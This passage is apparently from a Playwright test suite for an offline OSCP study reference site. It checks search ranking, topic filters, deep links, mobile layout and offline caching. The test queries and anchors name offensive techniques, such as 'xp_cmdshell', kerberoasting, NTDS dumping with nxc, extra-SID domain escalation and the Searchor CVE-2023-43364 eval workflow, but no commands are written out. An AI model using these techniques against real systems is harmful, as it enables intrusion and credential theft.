  const extra=page.locator('.topic-list .topic-secondary').last(),label=(await extra.textContent()).trim();
  assert.equal(await extra.isVisible(),false);
  await page.locator('#topic-filter').fill(label);assert.ok(await extra.isVisible());
  await page.locator('#topic-filter').fill('');
  await page.locator('.topic-controls button').click();assert.ok(await extra.isVisible());
  await page.locator('.topic-controls button').click();assert.equal(await extra.isVisible(),false);
  await page.locator('#section-jump').selectOption('topic-directory');
  assert.ok(await extra.isVisible());
  // Navigation deliberately transfers focus on the next animation frame.
  await page.waitForFunction(()=>document.querySelector('#topic-filter')===document.activeElement);
  for(const [q,href] of [['supplied ad credentials','ad-creds-card.html#start'],['recovered credential','host-creds-card.html#context'],['internal service','pivot-card.html#pick']])
   assert.ok((await search(q)).some(row=>row.href===href),q);
  await page.locator('[data-search-close]').click();
 });
 await check('reviewed workflows are first-hit shortcuts in default OSCP search',async()=>{
  await goto('index.html');
  for(const [q,href] of [
   ['jdwp','advanced.html#nav-local-debug-service'],['jdb','advanced.html#nav-local-debug-service'],
   ['extrasid','ad.html#nav-child-parent-extra-sid'],['extra sid','ad.html#nav-child-parent-extra-sid'],
   ['searchor','web.html#searchor-eval-workflow'],['cve-2023-43364','web.html#searchor-eval-workflow'],
   ['puttygen','credential-workflows.html#reader-putty-key'],['ppk','credential-workflows.html#reader-putty-key']
  ]){const rows=await search(q);assert.equal(rows[0]?.href,href,q);assert.equal(rows[0]?.policy,false,q)}
  await page.locator('[data-search-close]').click();
 });
 await check('new workflow deep links reveal their content and fit mobile',async()=>{
  await page.setViewportSize({width:390,height:844});
  for(const route of ['advanced.html#jdwp-evaluate','web.html#searchor-eval-workflow','credential-workflows.html#reader-putty-key','ad.html#nav-child-parent-extra-sid']){
   await goto(route);const id=route.split('#')[1];assert.ok(await page.locator('#'+id).isVisible(),route);
   const open=await page.locator('#'+id).evaluate(n=>{for(let p=n;p;p=p.parentElement)if(p.tagName==='DETAILS'&&!p.open)return false;return true});assert.ok(open,route);
   assert.ok(await page.evaluate(()=>document.documentElement.scrollWidth<=innerWidth+2),route+' horizontal overflow');
  }
 });
 await check('repaired topic entries reveal workflows and service section stays visible',async()=>{
  for(const [file,id] of [['privesc.html','gcore-credential-workflow'],['privesc.html','unknown-suid-workflow'],['privesc.html','runtime-library-workflow'],['transfers.html','scp-transport-fallback'],['services.html','nav-113-ident'],['web.html','openfire-console-workflow'],['web.html','searchor-eval-workflow']]){
   await goto(file);await page.locator('.topics-toggle').click();
   const link=page.locator('#topic-directory a[href="#'+id+'"]');
   await page.locator('#topic-filter').fill(await link.textContent());
   assert.ok(await link.isVisible(),file+' '+id);await link.click();
   assert.equal(new URL(page.url()).hash,'#'+id);assert.ok(await page.locator('#'+id).isVisible(),id);
  }
  await goto('services.html');await page.locator('.topics-toggle').click();
  assert.ok(await page.locator('#topic-directory a[href="#product-service-workflows"]').isVisible());
  await page.locator('#section-jump').selectOption('product-service-workflows');
  assert.equal(new URL(page.url()).hash,'#product-service-workflows');
 });
 await check('topic filter reports hidden-only matches and refreshes after mode changes',async()=>{
  await goto('ad.html');await page.locator('.topics-toggle').click();
  const hiddenLink=page.locator('#topic-directory li.exam-scope-hidden a').first();
  const label=(await hiddenLink.textContent()).trim();
  const href=await hiddenLink.getAttribute('href');
  await page.locator('#topic-filter').fill(label);
  assert.equal(await page.locator('.topic-list li:visible').count(),0);
  assert.ok(await page.locator('.topic-empty').isVisible());
  assert.match(await page.locator('.topic-empty').textContent(),/in this view/);
  await page.evaluate(()=>window.__setExamMode(false));
  await page.waitForFunction(()=>document.querySelector('.topic-empty').hidden);
  assert.ok(await page.locator('#topic-directory a[href="'+href+'"]').isVisible());
  await page.evaluate(()=>window.__setExamMode(true));
  await page.waitForFunction(()=>!document.querySelector('.topic-empty').hidden);
  assert.equal(await page.locator('.topic-list li:visible').count(),0);
  await page.locator('#topic-filter').fill('no-such-topic-9d650');
  assert.ok(await page.locator('.topic-empty').isVisible());
  await page.locator('#topic-filter').fill('');
  assert.equal(await page.locator('.topic-empty').isVisible(),false);
  assert.ok(await page.locator('.topic-list li:visible').count()>0);
 });
 let searchLatency=null;
 await check('pages load fully with no external network dependency (offline-ready)',async()=>{
  await page.setViewportSize({width:1280,height:900});
  const external=[];
  const handler=route=>{const u=new URL(route.request().url());if(u.hostname==='127.0.0.1'){route.continue()}else{external.push(u.href);route.abort()}};
  await context.route('**/*',handler);
  try{
   for(const file of ['index.html','field-decision-workbook.html','credential-workflows.html','quick-cards.html','services.html']){
    await goto(file);assert.ok(await page.evaluate(()=>Boolean(window.__referenceNavigationReady&&window.StudyModes?.ready)),file);
   }
   assert.ok((await search('ident')).length>0,'search works with external network blocked');
   await page.locator('[data-search-close]').click();
  } finally {await context.unroute('**/*',handler)}
  assert.deepEqual(external,[],'page requested an external host: '+external.join(', '));
 });
 await check('new card and workflow pages fit a 390px viewport without overflow or errors',async()=>{
  await page.setViewportSize({width:390,height:844});
  const before=errors.length;
  for(const file of ['field-decision-workbook.html','credential-workflows.html','script-workflows.html','quick-cards.html','access-card.html','scripts-card.html','transfer-card.html','ad-creds-card.html','host-creds-card.html','database-card.html']){
   await goto(file);
   assert.ok(await page.locator('#main-content').isVisible(),file+' main hidden');
   assert.ok(await page.evaluate(()=>document.documentElement.scrollWidth<=innerWidth+1),file+' horizontal overflow');
  }
  assert.equal(errors.length,before,'a narrow card/workflow page raised an error or 4xx');
 });
 await check('decision workbook exposes each evidence record and is searchable',async()=>{
  await page.setViewportSize({width:1280,height:900});await goto('field-decision-workbook.html');
  for(const id of ['run-health','command-result','lead-verification','credential-and-access-matrix','network-retry-record','evidence-to-report']){
   assert.equal(await page.locator('#'+id).count(),1,id+' missing');
  }
  await goto('index.html');
  const results=await search('evidence to decision');
  assert.ok(results.some(r=>r.href?.startsWith('field-decision-workbook.html')),'workbook absent from search');
  await page.locator('[data-search-close]').click();
 });
 await check('quick guides suppress parser tokens and stale plugin citations',async()=>{
  await page.goto(base+'/command-primitives.html',{waitUntil:'domcontentloaded'});
  await page.waitForFunction(()=>typeof COMMAND_PRIMITIVES!=='undefined'&&Array.isArray(COMMAND_PRIMITIVES));
  assert.equal(await page.locator('#rows article').count(),0,'crosswalk should start with a search prompt');
  await page.locator('#q').fill('nmap');
  assert.ok(await page.locator('#rows article').count()>0,'valid command rows missing');
  assert.equal(await page.locator('#rows article h2').filter({hasText:/^copy\s*→/i}).count(),0,'copy-button parser token shown');
  await page.goto(base+'/citation-quick-guide.html',{waitUntil:'domcontentloaded'});
  await page.waitForFunction(()=>typeof CITATION_ROWS!=='undefined'&&Array.isArray(CITATION_ROWS));
  assert.equal(await page.locator('#rows article').count(),0,'citations should start with a search prompt');
  assert.ok(await page.evaluate(()=>CITATION_ROWS.every(x=>x.category!=='AutoRecon plugin')),'stale static AutoRecon plugin rows remain');
 });
 await check('search ranking stays under the recorded latency budget',async()=>{
  await page.setViewportSize({width:1280,height:900});await goto('index.html');
  if(!await page.locator('.search-dialog').evaluate(el=>el.open))await page.locator('[data-open-search]').click();
  await page.locator('#site-query').fill('credential');
  await page.waitForFunction(()=>Array.isArray(window.REFERENCE_SEARCH)&&window.REFERENCE_SEARCH.length>3000);
  const BUDGET_MS=250; // recorded threshold: synchronous full-index (3000+ record) ranking + render
  const {timings,records}=await page.evaluate(()=>{
   const input=document.querySelector('#site-query');
   const fire=v=>{input.value=v;input.dispatchEvent(new Event('input',{bubbles:true}))};
   fire('warmup');fire(''); // JIT warmup, excluded from timing
   const queries=['credential','smb relay','kerberoast','xp_cmdshell','pivot ligolo','sudo','nxc ntds','firefox'],out=[];
   for(const q of queries){fire('');const t0=performance.now();fire(q);out.push(performance.now()-t0)}
   return {timings:out,records:window.REFERENCE_SEARCH.length};
  });
  const sorted=timings.slice().sort((a,b)=>a-b),median=sorted[Math.floor(sorted.length/2)],max=Math.max(...timings);
  console.log(`  search latency ms — median ${median.toFixed(1)}, max ${max.toFixed(1)}, budget ${BUDGET_MS} (${records} records)`);
  searchLatency={medianMs:Number(median.toFixed(1)),maxMs:Number(max.toFixed(1)),budgetMs:BUDGET_MS,queries:timings.length,records};
  assert.ok(max<BUDGET_MS,`search ranking ${max.toFixed(1)}ms exceeded the ${BUDGET_MS}ms budget`);
  await page.locator('[data-search-close]').click();
 });
 await check('historical copy preserves corrections through independent asset failures',async()=>{
  for(const blocked of [[],['copy.js'],['copy.js','navigation.js'],['copy.js','resilience.js']]){
   const c=await browser.newContext();
   await c.addInitScript(()=>{localStorage.setItem('examMode','1');localStorage.setItem('studyModes.v1.preference','pen200')});
   for(const file of blocked)await c.route('**/'+file,route=>route.abort());
   const p=await c.newPage(),faults=[];p.on('pageerror',e=>faults.push(e.message));
   try{
    await p.goto(base+'/credential-workflows.html#cw-ad-known-pair-reference');
    await p.waitForFunction(()=>document.readyState==='complete'&&typeof window.__copyText==='function');
    await p.evaluate(()=>Object.defineProperty(navigator,'clipboard',{value:{writeText:async()=>{throw Error('fixture denied')}}}));
    for(const id of ['cw-ad-known-pair-reference','cw-local-known-pair-reference','reader-archive-config-reference']){
     const pre=p.locator('#'+id+' pre').first();
     const expected=await pre.evaluate(pre=>{
      const container=pre.closest('[data-content-status="historical"]');
      window.__expandContaining?.(container,{remember:false});
      for(let node=container;node;node=node.parentElement)if(node.tagName==='DETAILS')node.open=true;
      const d=container.dataset;
      return ['Historical reference: '+d.correction,'Current procedure: '+d.currentRoute,'The original example remains on the page for inspection.'].join('\n');
     });
     await pre.evaluate(pre=>(pre.querySelector('button.copy')||pre.previousElementSibling.querySelector('button.copy')).click());
     await pre.locator('.copy-fallback').waitFor({state:'visible'});
     assert.equal(await pre.locator('.copy-fallback').inputValue(),expected,blocked.join(',')+' '+id);
     const label=await pre.evaluate(pre=>(pre.querySelector('button.copy')||pre.previousElementSibling.querySelector('button.copy')).getAttribute('aria-label'));
     assert.match(label,/correction/i);
    }
    assert.deepEqual(faults,[]);
   }finally{await c.close()}
  }
 });
 await check('cross-tab study reset clears clean fields and preserves unsaved draft recovery',async()=>{
  const c=await browser.newContext(),a=await c.newPage(),b=await c.newPage();
  try{
   await a.goto(base+'/workflow-windows-control-flow.html?study=pen200');
   await a.waitForFunction(()=>window.StudyProgress);
   const seed=await a.evaluate(()=>{
    const f=document.getElementById('study-evidence-form'),key=window.StudyModes.active+'/'+f.dataset.unit;
    const state=window.StudyCore.empty(),now=new Date().toISOString();
    state.records[key]={status:'reviewed',context:Object.fromEntries(window.StudyCore.fields.map(k=>[k,'Saved '+k])),interval_days:30,updated_at:now,due_at:now,provenance:'self-reported',reused_from:null,outcome:'met'};
    return {key,state};
   });
   await b.goto(base+'/index.html');await b.waitForFunction(()=>window.OSCPStore);
   await b.evaluate(state=>window.OSCPStore.set('studyModes.v1.evidence',JSON.stringify(state)),seed.state);
   await a.waitForFunction(()=>document.querySelector('[name="task"]').value==='Saved task');
   assert.equal(await a.locator('[name="status"]').inputValue(),'reviewed');
   await b.evaluate(()=>window.OSCPStore.remove('studyModes.v1.evidence'));
   await a.waitForFunction(()=>document.querySelector('[name="status"]').value==='read');
   assert.equal(await a.locator('[name="status"]').inputValue(),'read');
   assert.equal(await a.locator('[name="interval_days"]').inputValue(),'7');
   assert.equal(await a.locator('[name="outcome"]').inputValue(),'not-assessed');
   for(const field of ['task','platform','build','artifact','rights','interpretation','hints'])assert.equal(await a.locator('[name="'+field+'"]').inputValue(),'');
   await a.locator('[name="task"]').fill('Unsaved draft task');
   await b.evaluate(state=>window.OSCPStore.set('studyModes.v1.evidence',JSON.stringify(state)),seed.state);
   await a.waitForFunction(()=>document.getElementById('study-evidence-feedback').textContent.includes('unsaved draft'));
   assert.equal(await a.locator('[name="task"]').inputValue(),'Unsaved draft task');
   const pending=a.waitForEvent('download');await a.evaluate(()=>window.StudyProgress.exportData());
   const download=await pending,recovery=JSON.parse(await fs.readFile(await download.path(),'utf8'));
   assert.equal(recovery.working_state.drafts[seed.key].context.task,'Unsaved draft task');
   assert.equal(JSON.parse(recovery.original_study_data).records[seed.key].context.task,'Saved task');
  }finally{await c.close()}
 });

 await check('Phase 7 contextual orientation and nonduplicating section outlines',async()=>{
  await goto('services.html');
  assert.equal(await page.locator('main .reference-context').count(),1);
  assert.equal(await page.locator('main .page-outline').count(),0,'services already has topic directory');
  assert.match(await page.locator('main .reference-crumbs').innerText(),/Home.*Enumerate.*Services/s);
  const previous=page.locator('main .reference-nearby a').first();
  assert.equal(await previous.getAttribute('href'),'enumeration.html');
  const extra=page.locator('.directory-extras');
  assert.equal(await extra.count(),1);
  const extendedCount=await page.evaluate(()=>window.REFERENCE_EXTRA_PAGES.length);
  assert.equal(await extra.locator('.directory-extra-groups a').count(),extendedCount);
  await page.locator('.site-directory > summary').click();
  await extra.locator('summary').click();
  assert.equal(await extra.locator('a[href*="workflow-linux-runtime-triage.html"]').count(),1);
  await goto('workflow-linux-runtime-triage.html');
  assert.equal(await page.locator('main .reference-context').count(),1);
  const outline=page.locator('main .page-outline');
  assert.equal(await outline.count(),1,'workflow needs a compact section outline');
  assert.equal(await outline.locator('a').count(),12);
  await outline.locator('summary').click();
  const first=outline.locator('a').first();
  assert.equal(await first.getAttribute('href'),'#use-now');
  await first.click();
  await page.locator('main .page-outline a[aria-current="location"]').first().waitFor();
  assert.equal(await first.getAttribute('aria-current'),'location');
  await goto('index.html');
  assert.equal(await page.locator('main .reference-context').count(),0,'home does not need breadcrumbs');
 });
 await check('Phase 7 reference context remains usable on narrow screens',async()=>{
  for(const width of [320,375,768,1280]){
   await page.setViewportSize({width,height:800});
   await goto('workflow-linux-runtime-triage.html');
   const measure=await page.evaluate(()=>({
    pageOverflow:document.documentElement.scrollWidth>innerWidth+2,
    outline:document.querySelector('.page-outline')?.getBoundingClientRect().width,
    nav:document.querySelector('.reference-context')?.getBoundingClientRect().width
   }));
   assert.equal(measure.pageOverflow,false,`viewport ${width} has horizontal overflow`);
   assert.ok(measure.outline>0 && measure.nav>0,`viewport ${width} is missing navigation`);
  }
  await page.setViewportSize({width:1280,height:900});
 });
 await check('Phase 8 extended library survives directory re-render and retains open state',async()=>{
  await goto('services.html');
  const library=page.locator('.directory-extras');
  const extendedCount=await page.evaluate(()=>window.REFERENCE_EXTRA_PAGES.length);
  assert.equal(await library.locator('a').count(),extendedCount);
  await page.locator('.site-directory>summary').click();
  await library.locator('summary').click();
  assert.equal(await library.getAttribute('open'),'');
  await page.evaluate(()=>window.dispatchEvent(new CustomEvent('exam-mode-sync',{detail:{on:true}})));
  assert.equal(await page.locator('.directory-extras a').count(),extendedCount);
  assert.equal(await page.locator('.directory-extras').getAttribute('open'),'');
  assert.ok(await page.locator('.directory-recent').count(),'recent entries survived the same re-render');
 });
 await check('Phase 8 offline page-title search includes extended library',async()=>{
  const c=await browser.newContext();
  await c.route('**/search-index.js',route=>route.abort());
  const p=await c.newPage();
  try {
   await p.goto(base+'/index.html');
   await p.waitForFunction(()=>window.__referenceNavigationReady);
   await p.locator('[data-open-search]').click();
   await p.locator('#site-query').fill('Adapt a small script');
   await p.locator('[data-search-retry]').waitFor({state:'visible'});
   await p.locator('#search-extras').setChecked(true);
   await p.locator('#site-query').fill('Adapt a small script');
   assert.ok(await p.locator('.search-result[href^="workflow-robust-scripting.html#"]').count(),
      'supplementary workflow should be findable when full index is unavailable');
  } finally {await c.close()}
 });
 await check('workbook and quick-guide data survive an offline reload',async()=>{
  const c=await browser.newContext({serviceWorkers:'allow'}),p=await c.newPage();
  try {
   await p.goto(base+'/offline-use.html');
   const assets=['field-decision-workbook.html','citation-quick-guide.html','citation-quick-guide-data.js','command-primitives.html','command-primitives-data.js'];
   const cached=await p.evaluate(async assets=>{
    const reg=await navigator.serviceWorker.register('sw.js',{scope:'./'});
    await navigator.serviceWorker.ready;
    return await new Promise((resolve,reject)=>{
     const channel=new MessageChannel(),timer=setTimeout(()=>reject(Error('offline prefetch timed out')),15000);
     channel.port1.onmessage=e=>{if(e.data?.type==='complete'){clearTimeout(timer);resolve(e.data)}};
     reg.active.postMessage({action:'PREFETCH',assets},[channel.port2]);
    });
   },assets);
   assert.equal(cached.done,assets.length,'offline prefetch missed an asset');
   assert.equal(cached.failed,0,'offline prefetch had failures');
   await c.setOffline(true);
   await p.goto(base+'/field-decision-workbook.html',{waitUntil:'domcontentloaded'});
   assert.equal(await p.locator('#cross-host-synthesis').count(),1);
   await p.goto(base+'/citation-quick-guide.html',{waitUntil:'domcontentloaded'});
   assert.ok(await p.evaluate(()=>typeof CITATION_ROWS!=='undefined'&&CITATION_ROWS.length>100));
   await p.goto(base+'/command-primitives.html',{waitUntil:'domcontentloaded'});
   assert.ok(await p.evaluate(()=>typeof COMMAND_PRIMITIVES!=='undefined'&&COMMAND_PRIMITIVES.length>100));
  } finally {await c.close()}
 });

 const result={browser:await browser.version(),engine:engineName,checks,passed:checks.length,failed:failures.length,failures,errors,searchLatency};
 if(process.env.TEST_REPORT)await fs.writeFile(process.env.TEST_REPORT,JSON.stringify(result,null,2)+'\n');
 console.log(JSON.stringify(result));
 if(failures.length){console.log(`\n# ${failures.length} check(s) FAILED on ${engineName}:`);for(const f of failures)console.log('  - '+f);process.exitCode=1}
} finally {await browser.close();await new Promise(r=>server.close(r));await fs.rm(fixtureDir,{recursive:true,force:true})}
